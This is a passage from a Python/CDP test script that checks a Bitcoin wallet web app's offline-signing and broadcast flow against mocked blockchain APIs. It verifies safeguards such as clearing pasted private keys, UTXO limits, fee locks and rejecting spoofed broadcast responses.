                    if (url === "https://blockstream.info/api/tx" && opts && opts.method === "POST") {{
                        var txid2 = TxSigner.inspectRawTx(opts.body, false).txid;
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(txid2) }});
                    }}
                    // 3. blockchain.info mainnet UTXO + broadcast
                    if (url.indexOf("https://blockchain.info/unspent?active=" + encodeURIComponent(SRC_ADDR)) === 0) {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            text: () => Promise.resolve(JSON.stringify({{
                                unspent_outputs: [{{ tx_hash_big_endian: UTXO1_TXID.toUpperCase(), tx_output_n: 0, value: 500000, confirmations: 3 }}]
                            }}))
                        }});
                    }}
                    if (url === "https://blockchain.info/pushtx?cors=true" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("Transaction Submitted") }});
                    }}
                    // 4. blockchair.com mainnet UTXO + broadcast
                    if (url.indexOf("https://api.blockchair.com/bitcoin/dashboards/address/" + encodeURIComponent(SRC_ADDR)) === 0) {{
                        var dataObj = {{}};
                        dataObj[SRC_ADDR] = {{ utxo: [{{ block_id: 870000, transaction_hash: UTXO1_TXID, index: 0, value: 500000 }}] }};
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(JSON.stringify({{ data: dataObj }})) }});
                    }}
                    if (url === "https://api.blockchair.com/bitcoin/push/transaction" && opts && opts.method === "POST") {{
                        var bodyObj = JSON.parse(opts.body);
                        var txid4 = TxSigner.inspectRawTx(bodyObj.data, false).txid;
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(JSON.stringify({{ data: {{ transaction_hash: txid4 }} }})) }});
                    }}
                    return Promise.reject(new Error("Unexpected mocked mainnet URL: " + url));
                }};

                // 切换到「离线签名 & 广播」-> 默认应选中第 ① 步「联网准备账单」
                document.getElementById("tabtxsigner").click();
                assert(document.getElementById("txstepbtnprep").classList.contains("active"), "Step 1 button must be active by default");
                assert(document.getElementById("txstepbtnprep").getAttribute("aria-selected") === "true", "Step 1 button aria-selected must be true");
                assert(!document.getElementById("txpanelprep").classList.contains("tx-step-hidden"), "Step 1 panel must be visible by default");
                assert(document.getElementById("txpanelsign").classList.contains("tx-step-hidden"), "Step 2 panel must be hidden by default");

                // 防误贴私钥：在联网第 ① 步公开地址框粘贴 WIF 私钥 -> 立即自动清空、零网络请求、不回显私钥！
                fetchLog = [];
                var prepAddrEl = document.getElementById("txprepaddr");
                prepAddrEl.value = SRC_WIF;
                prepAddrEl.dispatchEvent(new Event("input"));
                assert(prepAddrEl.value === "", "WIF pasted into public Step 1 address field must be immediately cleared");
                var prepErrText = document.getElementById("txpreperror").textContent;
                assert(prepErrText.indexOf("WIF") !== -1 && prepErrText.indexOf(SRC_WIF) === -1, "Must warn without echoing WIF");
                assert(fetchLog.length === 0, "Zero network request when WIF pasted");

                prepAddrEl.value = SRC_ADDR;

                // 逐个验证 blockstream / blockchain / blockchair 不向未选中的 mempool 静默泄漏请求
                var nonMempool = ["blockstream", "blockchain", "blockchair"];
                for (var p = 0; p < nonMempool.length; p++) {{
                    fetchLog = [];
                    document.getElementById("txprepnode").value = nonMempool[p];
                    document.getElementById("txprepfetchbtn").click();
                    await tick(60);
                    assert(fetchLog.length === 1, nonMempool[p] + " should make exactly 1 request, got " + JSON.stringify(fetchLog));
                    assert(fetchLog[0].opts.credentials === "omit", nonMempool[p] + " must omit credentials");
                    assert(fetchLog[0].opts.referrerPolicy === "no-referrer", nonMempool[p] + " must set no-referrer");
                    assert(document.querySelectorAll("#txpreputxolist .tx-utxo-item").length === 1, nonMempool[p] + " UTXO rendered");
                }}

                // 压力测试 >200 笔 UTXO（模拟 207 笔粉尘 + 末尾 1 笔 1 BTC 大额）：必须按金额降序且最多勾 200 笔、超限项禁勾、按钮切换为「全都不选」↔「全选前 200 笔」
                var savedMainFetch = window.fetch;
                var manyUtxos = [];
                for (var mu = 0; mu < 207; mu++) {{
                    var muTxid = mu.toString(16);
                    while (muTxid.length < 64) muTxid = "0" + muTxid;
                    manyUtxos.push({{ txid: muTxid, vout: 0, value: 546, status: {{ confirmed: true }} }});
                }}
                manyUtxos.push({{ txid: "fe".repeat(32), vout: 0, value: 100000000, status: {{ confirmed: true }} }});
                window.fetch = function (url, opts) {{
                    if (url === "https://mempool.space/api/address/" + encodeURIComponent(SRC_ADDR) + "/utxo") {{
                        return Promise.resolve({{ ok: true, status: 200, json: () => Promise.resolve(manyUtxos) }});
                    }}
                    return savedMainFetch(url, opts);
                }};
                document.getElementById("txprepnode").value = "mempool";
                document.getElementById("txprepfetchbtn").click();
                await tick(80);
                var manyItems = document.querySelectorAll("#txpreputxolist .tx-utxo-item");
                var manyChecks = document.querySelectorAll("#txpreputxolist .tx-utxo-check");
                var manyCheckedCount = document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length;
                assert(manyItems.length === 208, "Expected 208 UTXO items rendered, got " + manyItems.length);
                assert(manyItems[0].textContent.indexOf("1 BTC") !== -1, "Largest 1 BTC UTXO must be sorted to top");
                assert(manyCheckedCount === 200, "Must auto-select at most 200 UTXOs, got " + manyCheckedCount);
                assert(manyChecks[0].checked === true, "Top 1 BTC UTXO must be checked");
                assert(manyChecks[200].checked === false && manyChecks[200].disabled === true, "201st UTXO must be unchecked and disabled at limit");
                assert(manyItems[200].classList.contains("is-disabled"), "201st UTXO row must have is-disabled class");
                var utxoMetaEl = document.getElementById("txpreputxometa");
                assert(getComputedStyle(utxoMetaEl).display === "block" && utxoMetaEl.classList.contains("is-limit"), "Limit meta banner must be visible");
                assert(utxoMetaEl.textContent.indexOf("200 / 208") !== -1, "Meta must show 200 / 208, got " + utxoMetaEl.textContent);
                var selToggleBtn = document.getElementById("txprepselectall");
                assert(selToggleBtn.textContent === "全都不选" && selToggleBtn.getAttribute("aria-pressed") === "true", "Select-all button must switch to 全都不选 at max, got " + selToggleBtn.textContent);

                // 强制尝试突破 200 笔勾选上限 -> 必须被兜底拦截
                manyChecks[200].disabled = false;
                manyChecks[200].checked = true;
                manyChecks[200].dispatchEvent(new Event("change"));
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 200, "Must block checking 201st UTXO");
                assert(manyChecks[200].checked === false && manyChecks[200].disabled === true, "201st UTXO must snap back unchecked & disabled");

                // 取消 1 笔 -> 剩余项立即恢复可勾选，按钮切换为「全选前 200 笔」
                manyChecks[199].checked = false;
                manyChecks[199].dispatchEvent(new Event("change"));
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 199, "Should be 199 checked");
                assert(manyChecks[200].disabled === false && !manyItems[200].classList.contains("is-disabled"), "Unchecked items must re-enable below limit");
                assert(!utxoMetaEl.classList.contains("is-limit"), "Limit style clears below 200");
                assert(selToggleBtn.textContent === "全选前 200 笔", "Button should say 全选前 200 笔, got " + selToggleBtn.textContent);

                // 点「全选前 200 笔」-> 补齐到 200 笔且按钮变回「全都不选」；再点「全都不选」-> 全部取消
                selToggleBtn.click();
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 200, "Select top 200 should select exactly 200");
                assert(selToggleBtn.textContent === "全都不选", "Button must toggle back to 全都不选");
                selToggleBtn.click();
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 0, "Deselect all must uncheck all 208");
                assert(document.getElementById("txprepsumin").textContent === "0 BTC", "Sum must be 0 BTC after deselect all");
                assert(manyChecks[200].disabled === false, "All checkboxes enabled after deselect all");
                assert(selToggleBtn.textContent === "全选前 200 笔", "Button shows 全选前 200 笔 after deselect all");

                // 验证超限账单独立错误码展示（在步骤 ② 导入 201 笔输入的账单，不再误报「不支持的账单格式或版本」）
                var overLimitBill = JSON.stringify({{
                    v: 1, t: "bbw-tx", net: "main", chain: "mainnet", from: SRC_ADDR,
                    "in": manyUtxos.slice(0, 201).map(function (x) {{ return {{ txid: x.txid, vout: x.vout, sats: x.value, type: "p2wpkh" }}; }}),
                    out: [{{ addr: DST1, sats: 10000 }}]
                }});
                assert(TxUI.importBillJson(overLimitBill) === false, "201-input bill import must fail");
                var impErrTxt = document.getElementById("tximportstatus").textContent;
                assert(impErrTxt.indexOf("200") !== -1 && impErrTxt.indexOf("201") !== -1, "Must show dedicated 200/201 limit error, got " + impErrTxt);
                assert(impErrTxt.indexOf("不支持的账单格式") === -1, "Must NOT misreport unsupported format error");

                // 验证其他拆出的独立错误码在 UI 层均精确展示（不误报「签名失败」或「不支持的账单格式」）
                assert(TxUI.importBillJson("{{" + "x".repeat(200005) + "}}") === false, "Oversized bill must fail");
                var tooLargeErr = document.getElementById("tximportstatus").textContent;
                assert(tooLargeErr.indexOf("200,000") !== -1 && tooLargeErr.indexOf("不支持的账单格式") === -1 && tooLargeErr.indexOf("签名失败") === -1, "Must show BILL_TOO_LARGE error, got " + tooLargeErr);

                var badScriptBill = JSON.stringify({{
                    v: 1, t: "bbw-tx", net: "main", chain: "mainnet",
                    "in": [{{ txid: "aa".repeat(32), vout: 0, sats: 10000, type: "p2tr" }}],
                    out: [{{ addr: DST1, sats: 9000 }}]
                }});
                assert(TxUI.importBillJson(badScriptBill) === false, "Invalid scriptType bill must fail");
                var badScriptErr = document.getElementById("tximportstatus").textContent;
                assert(badScriptErr.indexOf("p2wpkh") !== -1 && badScriptErr.indexOf("签名失败") === -1, "Must show dedicated scriptType error, got " + badScriptErr);

                var overflowBill = JSON.stringify({{
                    v: 1, t: "bbw-tx", net: "main", chain: "mainnet",
                    "in": [
                        {{ txid: "aa".repeat(32), vout: 0, sats: 1500000000000000, type: "p2wpkh" }},
                        {{ txid: "bb".repeat(32), vout: 0, sats: 1500000000000000, type: "p2wpkh" }}
                    ],
                    out: [{{ addr: DST1, sats: 9000 }}]
                }});
                assert(TxUI.importBillJson(overflowBill) === false, "Overflow bill must fail");
                var overflowErr = document.getElementById("tximportstatus").textContent;
                assert(overflowErr.indexOf("21,000,000") !== -1 && overflowErr.indexOf("签名失败") === -1, "Must show dedicated overflow error, got " + overflowErr);

                // 验证步骤 ① 输出地址栏误贴 WIF 私钥也会立即清空并告警（与文案一致）
                var prepOutAddrEl = document.querySelector("#txprepoutlist .tx-out-addr");
                prepOutAddrEl.value = SRC_WIF;
                prepOutAddrEl.dispatchEvent(new Event("input"));
                assert(prepOutAddrEl.value === "", "WIF pasted into output address must be immediately cleared");
                var outWifErr = document.getElementById("txprepbuilderr").textContent;
                assert(outWifErr.indexOf("WIF") !== -1 && outWifErr.indexOf(SRC_WIF) === -1, "Output WIF warning must appear without echoing WIF");

                document.getElementById("tximportclearbtn").click();
                window.fetch = savedMainFetch;

                // 使用 mempool 查询（返回 2 条合法 UTXO + 1 条重复 + 1 条畸形，应精准过滤为 2 条合计 0.008 BTC）
                fetchLog = [];
                document.getElementById("txprepnode").value = "mempool";
                document.getElementById("txprepfetchbtn").click();
                await tick(60);
                assert(fetchLog.length === 2, "mempool should fetch utxo + fees");
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-item").length === 2, "Should deduplicate & filter malformed UTXOs to 2");
                assert(document.getElementById("txprepfeerate").value === "12", "halfHourFee=12 auto-filled");
                assert(document.getElementById("txprepsumin").textContent === "0.008 BTC", "Total input 0.008 BTC");

                // 验证普通数量（2 笔）下「全都不选」↔「全选全部余额」按钮往返切换
                assert(selToggleBtn.textContent === "全都不选" && selToggleBtn.getAttribute("aria-pressed") === "true", "All 2 checked -> button must be 全都不选, got " + selToggleBtn.textContent);
                selToggleBtn.click();
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 0, "Clicking 全都不选 unchecks both");
                assert(document.getElementById("txprepsumin").textContent === "0 BTC", "Sum 0 BTC after unchecking both");
                assert(selToggleBtn.textContent === "全选全部余额" && selToggleBtn.getAttribute("aria-pressed") === "false", "0 checked -> button must be 全选全部余额, got " + selToggleBtn.textContent);
                selToggleBtn.click();
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-check:checked").length === 2, "Clicking 全选全部余额 re-checks both");
                assert(document.getElementById("txprepsumin").textContent === "0.008 BTC", "Sum restored to 0.008 BTC");
                assert(selToggleBtn.textContent === "全都不选" && selToggleBtn.getAttribute("aria-pressed") === "true", "Re-checked all -> button back to 全都不选");

                // 构造多地址全额转出前，先验证步骤 ① 前置粉尘 / 零矿工费 / 地址复用提醒
                var row1 = document.querySelector("#txprepoutlist .tx-output-row");
                var prepWarnBox = document.getElementById("txprephighfeewarn");
                // 1) 粉尘金额提醒（P2WPKH < 294 sat）
                row1.querySelector(".tx-out-addr").value = DST1;
                row1.querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                row1.querySelector(".tx-out-amount").value = "0.000002"; // 200 sat < 294 dust
                row1.querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                assert(getComputedStyle(prepWarnBox).display === "block" && prepWarnBox.textContent.indexOf("粉尘") !== -1,
                    "Step 1 must display dust warning for 200 sat P2WPKH output, got: " + prepWarnBox.textContent);
                // 2) 零矿工费提醒（全部 0.008 BTC 原样转出）
                row1.querySelector(".tx-out-amount").value = "0.008";
                row1.querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                assert(getComputedStyle(prepWarnBox).display === "block" && prepWarnBox.textContent.indexOf("0") !== -1,
                    "Step 1 must display zero-fee warning, got: " + prepWarnBox.textContent);
                // 3) 地址复用提醒（填回原观察地址大写形式）
                row1.querySelector(".tx-out-addr").value = SRC_ADDR.toUpperCase();
                row1.querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                assert(getComputedStyle(prepWarnBox).display === "block" && prepWarnBox.textContent.indexOf("一址一用") !== -1,
                    "Step 1 must display address reuse warning, got: " + prepWarnBox.textContent);

                // 恢复正常多地址全额转出（中本聪一址一用：输出1 bc1q 转 0.003 BTC，输出2 bc1p 点「填入剩余全部」）
                row1.querySelector(".tx-out-addr").value = DST1;
                row1.querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                row1.querySelector(".tx-out-amount").value = "0.003";
                row1.querySelector(".tx-out-amount").dispatchEvent(new Event("input"));

                document.getElementById("txprepaddout").click();
                var outRows = document.querySelectorAll("#txprepoutlist .tx-output-row");
                assert(outRows.length === 2, "2 output rows created");
                outRows[1].querySelector(".tx-out-addr").value = DST2;
                outRows[1].querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                outRows[1].querySelector(".tx-fill-rem-btn").click();

                // 生成待签名账单
                document.getElementById("txprepbuildbtn").click();
                assert(document.getElementById("txprepbillresult").classList.contains("visible"), "Bill result visible");
                var builtMainnetBillJson = document.getElementById("txprepbilljson").textContent;
                var billObj = JSON.parse(builtMainnetBillJson);
                assert(billObj.net === "main" && billObj.chain === "mainnet" && billObj.from === SRC_ADDR && billObj.in.length === 2 && billObj.out.length === 2, "Bill JSON schema valid with chain=mainnet");
                assert(document.querySelectorAll("#txprepbillqr canvas").length === 1, "Bill QR rendered");

                // 直接导入第 ② 步离线签名
                document.getElementById("txprepsendtosign").click();
                assert(!document.getElementById("txpanelsign").classList.contains("tx-step-hidden"), "Step 2 active");
                assert(getComputedStyle(document.getElementById("txconfirmcard")).display === "block", "Confirm card visible");
                assert(document.getElementById("txconfirmcard").innerHTML.indexOf("主网 BTC") !== -1, "Confirm card explicitly shows Mainnet BTC badge");
                assert(document.getElementById("txconfirmcard").innerHTML.indexOf("tx-confirm-match ok") !== -1, "Bill source matches loaded brain wallet key");
                assert(document.getElementById("txsignbtn").disabled === false, "Sign button enabled for normal fee");

                // 防呆 1：换一个不匹配的私钥 -> 强拦截，不允许签出无效交易
                document.getElementById("txwif").value = WRONG_WIF;
                document.getElementById("txwif").dispatchEvent(new Event("input"));
                assert(document.getElementById("txconfirmcard").innerHTML.indexOf("tx-confirm-match warn") !== -1, "Confirm card warns mismatch");
                document.getElementById("txsignbtn").click();
                assert(getComputedStyle(document.getElementById("txerror")).display === "block", "Mismatched key must be blocked on sign");
                assert(!document.getElementById("txresultarea").classList.contains("visible"), "Must not produce signed tx on key mismatch");

                // 恢复正确的脑钱包私钥
                document.getElementById("txloadbrainwif").click();
                assert(document.getElementById("txwif").value === SRC_WIF, "Reloaded source WIF");

                // 防呆 2：高矿工费红色拦截条（把第 2 笔输出改为极小值，触发 fee > 5% 硬锁签名按钮）
                document.getElementById("txmanualtoggle").click();
                var signOuts = document.querySelectorAll("#txoutputslist .tx-output-row");
                var savedOut2Val = signOuts[1].querySelector(".tx-out-amount").value;
                signOuts[1].querySelector(".tx-out-amount").value = "0.0001";
                signOuts[1].querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                assert(getComputedStyle(document.getElementById("txhighfeegate")).display === "block", "High fee gate must appear");
                assert(document.getElementById("txsignbtn").disabled === true, "Sign button must be hard-locked on high fee");
                // 勾选确认后解锁
                document.getElementById("txhighfeeack").checked = true;
                document.getElementById("txhighfeeack").dispatchEvent(new Event("change"));
                assert(document.getElementById("txsignbtn").disabled === false, "Sign button unlocks after explicit ack");
                // 恢复正常金额 -> 红条消失
                signOuts[1].querySelector(".tx-out-amount").value = savedOut2Val;
                signOuts[1].querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                assert(getComputedStyle(document.getElementById("txhighfeegate")).display === "none", "High fee gate hides when normal");

                // 防呆 3：地址复用提醒（临时填入原脑钱包地址——特意测试大写 BC1Q 也要触发！）
                var savedOut1Addr = signOuts[0].querySelector(".tx-out-addr").value;
                signOuts[0].querySelector(".tx-out-addr").value = SRC_ADDR.toUpperCase();
                signOuts[0].querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                assert(getComputedStyle(document.getElementById("txreusewarn")).display === "block", "Uppercase BC1Q address reuse warning must show");
                signOuts[0].querySelector(".tx-out-addr").value = savedOut1Addr;
                signOuts[0].querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                assert(getComputedStyle(document.getElementById("txreusewarn")).display === "none", "Address reuse warning clears");

                // 防呆 4：BTC / sat 单位双向精确切换 + 零矿工费提醒 + 无 from 账单提醒 + 图文指引弹窗
                // 验证零矿工费提醒（临时将输出金额等于全部输入 0.008 BTC）
                var savedOut1Amt = signOuts[0].querySelector(".tx-out-amount").value;
                var savedOut2Amt = signOuts[1].querySelector(".tx-out-amount").value;
                signOuts[0].querySelector(".tx-out-amount").value = "0.005";
                signOuts[1].querySelector(".tx-out-amount").value = "0.003";
                signOuts[1].querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                assert(getComputedStyle(document.getElementById("txsafetywarn")).display === "block", "Zero-fee warning must display");
                signOuts[0].querySelector(".tx-out-amount").value = savedOut1Amt;
                signOuts[1].querySelector(".tx-out-amount").value = savedOut2Amt;
                signOuts[1].querySelector(".tx-out-amount").dispatchEvent(new Event("input"));

                document.getElementById("txunitsat").click();
                assert(document.getElementById("txsuminput").textContent === "800,000 sat", "Unit switch to sat exact: " + document.getElementById("txsuminput").textContent);
                document.getElementById("txunitbtc").click();
                assert(document.getElementById("txsuminput").textContent === "0.008 BTC", "Unit switch back to BTC exact");
                document.getElementById("txmanualhelpbtn").click();
                assert(getComputedStyle(document.getElementById("txhelpmodal")).display === "flex", "Help modal opens");
                document.getElementById("txhelpclosebtn").click();
                assert(getComputedStyle(document.getElementById("txhelpmodal")).display === "none", "Help modal closes");

                // 正式离线签名！
                document.getElementById("txsignbtn").click();
                assert(document.getElementById("txresultarea").classList.contains("visible"), "Signed result visible");
                var signedTxid = document.getElementById("txsignedtxid").textContent.trim();
                var signedHex = document.getElementById("txsignedhex").textContent.trim();
                var signedJsonText = document.getElementById("txsignedjson").textContent.trim();
                assert(/^[0-9a-f]{{64}}$/.test(signedTxid), "Valid 64-hex TXID");
                assert(document.querySelectorAll("#txsignedqr canvas").length === 1, "Signed TX QR canvas rendered");
                var signedJsonObj = JSON.parse(signedJsonText);
                assert(signedJsonObj.txid === signedTxid, "Decoded JSON txid must match signedTxid");
                assert(signedJsonObj.network === "mainnet", "Decoded JSON network must be mainnet");
                assert(signedJsonObj.inputs.length === 2 && signedJsonObj.outputs.length === 2, "Decoded JSON inputs/outputs count match");
                assert(/^<signature placeholder: \d+ bytes>$/.test(signedJsonObj.inputs[0].witness[0]), "Decoded JSON SegWit witness signature placeholder present");
                assert(signedJsonObj.outputs[0].address === {json.dumps(main_dst1["segwitAddress"])}, "Decoded JSON output 0 address match");
                assert(signedJsonObj.outputs[1].address === {json.dumps(main_dst2_p2tr)}, "Decoded JSON output 1 Taproot address match");
                assert(document.getElementById("txsignedhex").compareDocumentPosition(document.getElementById("txsignedjson")) & Node.DOCUMENT_POSITION_FOLLOWING, "Decoded JSON must appear below Raw TX Hex");

                // 安全防呆 5：验证广播节点伪造不同 TXID、Wi-Fi 认证页返回 200 HTML 会被拦截，以及恶意超高费率会被拒绝
                var realMockFetch = window.fetch;
                window.fetch = function (url, opts) {{
                    if (url === "https://mempool.space/api/tx" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("f".repeat(64)) }});
                    }}
                    if (url === "https://blockstream.info/api/tx" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Captive Portal Login</html>") }});
                    }}
                    if (url === "https://api.blockchair.com/bitcoin/push/transaction" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Proxy OK</html>") }});
                    }}
                    if (url === "https://blockchain.info/pushtx?cors=true" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Hotel Wi-Fi</html>") }});
                    }}
                    if (url === "https://mempool.space/api/v1/fees/recommended") {{
                        return Promise.resolve({{ ok: true, status: 200, json: () => Promise.resolve({{ fastestFee: 999999, halfHourFee: 999999, economyFee: 999999 }}) }});
                    }}
                    return realMockFetch(url, opts);
                }};
                // 测试恶意费率 999999 被过滤（#txprepfeerate 保持原值 12），且重新查询后旧账单必须被彻底清除（切换语言也不会复活）
                document.getElementById("txstepbtnprep").click();
                document.getElementById("txprepnode").value = "mempool";
                document.getElementById("txprepfetchbtn").click();
                await tick(60);
                assert(document.getElementById("txprepfeerate").value === "12", "Absurd fee rate 999999 must be ignored, got " + document.getElementById("txprepfeerate").value);
                assert(!document.getElementById("txprepbillresult").classList.contains("visible"), "Re-fetch must hide stale bill");
                assert(document.getElementById("txprepbilljson").textContent === "", "Re-fetch must clear stale bill JSON");
                I18n.setLang("en");
                I18n.setLang("zh");
                assert(!document.getElementById("txprepbillresult").classList.contains("visible"), "Language switch must NOT resurrect cleared bill");

                // 测试主网低谷期亚 1 聪推荐费率（如 fastest=1.4, half=0.8, economy=0.5）：提示栏正常展示且自动填入向上取整至 >=1 sat/vB
                window.fetch = function (url, opts) {{
                    if (url === "https://mempool.space/api/v1/fees/recommended") {{
                        return Promise.resolve({{ ok: true, status: 200, json: () => Promise.resolve({{ fastestFee: 1.4, halfHourFee: 0.8, economyFee: 0.5 }}) }});
                    }}
                    return realMockFetch(url, opts);
                }};
                document.getElementById("txprepfetchbtn").click();
                await tick(60);
                assert(getComputedStyle(document.getElementById("txprepfees")).display === "block" && document.getElementById("txprepfees").textContent.indexOf("0.5") !== -1,
                    "Sub-1 sat/vB recommended fees must be displayed, got: " + document.getElementById("txprepfees").textContent);
                assert(document.getElementById("txprepfeerate").value === "1",
                    "Sub-1 halfHourFee (0.8) must ceil to 1 sat/vB in input, got: " + document.getElementById("txprepfeerate").value);
                // 再验证小数 >1 费率（如 halfHourFee=1.2 -> 向上取整为 2 sat/vB）
                window.fetch = function (url, opts) {{
                    if (url === "https://mempool.space/api/v1/fees/recommended") {{
                        return Promise.resolve({{ ok: true, status: 200, json: () => Promise.resolve({{ fastestFee: 2.1, halfHourFee: 1.2, economyFee: 0.6 }}) }});
                    }}
                    return realMockFetch(url, opts);
                }};
                document.getElementById("txprepfetchbtn").click();
                await tick(60);
                assert(document.getElementById("txprepfeerate").value === "2",
                    "Fractional halfHourFee (1.2) must ceil to 2 sat/vB, got: " + document.getElementById("txprepfeerate").value);
                window.fetch = function (url, opts) {{
                    if (url === "https://mempool.space/api/tx" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("f".repeat(64)) }});
                    }}
                    if (url === "https://blockstream.info/api/tx" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Captive Portal Login</html>") }});
                    }}
                    if (url === "https://api.blockchair.com/bitcoin/push/transaction" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Proxy OK</html>") }});
                    }}
                    if (url === "https://blockchain.info/pushtx?cors=true" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve("<html>Hotel Wi-Fi</html>") }});
                    }}
                    return realMockFetch(url, opts);
                }};

                // 测试广播节点返回伪造 TXID 或 200 HTML 认证页均被严格拦截
                document.getElementById("txstepbtnsign").click();
                assert(document.getElementById("txsignedmeta").textContent.indexOf("主网 BTC") !== -1, "Signed meta stamps Mainnet BTC");
                document.getElementById("txfillbroadcast").click();
                assert(document.getElementById("txbroadcastbtnlabel").textContent.indexOf("主网 BTC") !== -1, "Mainnet broadcast button explicitly says 主网 BTC");
                var badNodes = ["mempool", "blockstream", "blockchair", "blockchain"];
                for (var bn = 0; bn < badNodes.length; bn++) {{
                    document.getElementById("txbroadcastnode").value = badNodes[bn];
                    document.getElementById("txbroadcastbtn").click();
                    await tick(60);
                    var spoofRes = document.getElementById("txbroadcastresult");
                    assert(spoofRes.classList.contains("error"), "Bad/spoofed broadcast response must fail for " + badNodes[bn] + ": " + spoofRes.textContent);
                }}

                // 验证 blockchair 返回非 64 位 hex 的 transaction_hash 时报异常响应而非 TXID 不一致
                window.fetch = function (url, opts) {{
                    if (url === "https://api.blockchair.com/bitcoin/push/transaction" && opts && opts.method === "POST") {{
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(JSON.stringify({{ data: {{ transaction_hash: "not-a-valid-txid" }} }})) }});
                    }}
                    return realMockFetch(url, opts);
                }};
                document.getElementById("txbroadcastnode").value = "blockchair";
                document.getElementById("txbroadcastbtn").click();
                await tick(60);
                var bcBadHashTxt = document.getElementById("txbroadcastresult").textContent;
                assert(bcBadHashTxt.indexOf("异常内容") !== -1 && bcBadHashTxt.indexOf("不一致") === -1, "Blockchair non-hex hash must report bad response, got " + bcBadHashTxt);
                window.fetch = realMockFetch;

                // 前往第 ③ 步链上广播（先确认点击 #txfillbroadcast 会自动清空此前残留的广播结果条）
                document.getElementById("txstepbtnsign").click();
                document.getElementById("txfillbroadcast").click();
                assert(!document.getElementById("txpanelbroad").classList.contains("tx-step-hidden"), "Step 3 active");
                assert(getComputedStyle(document.getElementById("txbroadcastresult")).display === "none", "Filling new signed TX must clear stale broadcast result");
                var previewHtml = document.getElementById("txbroadcastpreview").innerHTML;
                assert(previewHtml.indexOf(signedTxid) !== -1, "Preview shows TXID");
                assert(previewHtml.indexOf(DST1) !== -1 && previewHtml.indexOf(DST2) !== -1, "Preview decodes BOTH mainnet destination addresses (bc1q & bc1p)");
                assert(previewHtml.indexOf("主网 BTC") !== -1, "Preview displays Mainnet BTC target network");

                // 依次用全部 4 家主网节点广播，验证每家请求的 URL / Header / 浏览器链接 100% 走主网
                var allMainProviders = [
                    {{ key: "mempool", expPrefix: "https://mempool.space/tx/" }},
                    {{ key: "blockstream", expPrefix: "https://blockstream.info/tx/" }},
                    {{ key: "blockchain", expPrefix: "https://www.blockchain.com/explorer/transactions/btc/" }},
                    {{ key: "blockchair", expPrefix: "https://blockchair.com/bitcoin/transaction/" }}
                ];
                for (var b = 0; b < allMainProviders.length; b++) {{
                    fetchLog = [];
                    document.getElementById("txbroadcastnode").value = allMainProviders[b].key;
                    document.getElementById("txbroadcastbtn").click();
                    await tick(60);
                    assert(fetchLog.length === 1, "Broadcast should make 1 POST for " + allMainProviders[b].key);
                    assert(fetchLog[0].opts.credentials === "omit" && fetchLog[0].opts.referrerPolicy === "no-referrer", "Broadcast privacy opts");
                    var resBox = document.getElementById("txbroadcastresult");
                    assert(resBox.classList.contains("success"), "Broadcast success for " + allMainProviders[b].key + ": " + resBox.textContent);
                    var expHref = resBox.querySelector("a.tx-br-link").getAttribute("href");
                    assert(expHref === allMainProviders[b].expPrefix + signedTxid, "Explorer href mismatch for " + allMainProviders[b].key + ": " + expHref);
                }}

                window.__mainnetSignedHex = signedHex;
                window.__mainnetBillJson = builtMainnetBillJson;
                return {{ ok: true, txid: signedTxid, hexLen: signedHex.length }};
            }})()
            """)
            assert r_main["ok"] is True
            assert not cdp.exceptions and not cdp.console_errors, f"Console/Runtime errors: {cdp.exceptions} {cdp.console_errors}"
            print(f"  [PASS] 主网 Mock 全流程通过（TXID={r_main['txid'][:16]}..., {r_main['hexLen']} hex chars）")
            print(f"  [PASS] 4 家主网节点查询与广播、高矿工费硬锁、错私钥硬锁、地址复用预警、输出地址反解全部通过")

            # -----------------------------------------------------------------
            # Test 2.3: 跨网强隔离 & 异步竞态测试
            # -----------------------------------------------------------------
            print("\n=== [Layer 2.3] Chrome 真实浏览器：跨网强隔离与异步竞态压力测试 ===")
            r_iso = cdp.eval(f"""
            (async function () {{
                function assert(cond, msg) {{ if (!cond) throw new Error(msg); }}
                function tick(ms) {{ return new Promise(res => setTimeout(res, ms || 30)); }}

                var MAIN_ADDR = {json.dumps(main_src["segwitAddress"])};
                var TEST_ADDR = {json.dumps(test_src["segwitAddress"])};
                var MANUAL_MAIN_WIF = {json.dumps(main_wrong["privateKeyWif"])};

